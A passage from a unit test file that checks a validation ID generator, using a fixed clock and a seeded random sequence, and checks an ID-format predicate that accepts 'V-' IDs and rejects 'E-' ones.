    const next = createValidationIdGenerator({ clock: fixedClock('2026-12-05T09:30:00.000Z'), random: sequenceRandom([0xa1, 0xb2, 0xc3, 0xd4, 0xe5, 0xf6]) });
    expect(next()).toBe('V-20261205-a1b2c3d4e5f6');
    expect(isValidationId('V-20261205-a1b2c3d4e5f6')).toBe(true);
    expect(isValidationId('E-20261205-a1b2c3d4e5f6')).toBe(false);
  });
});
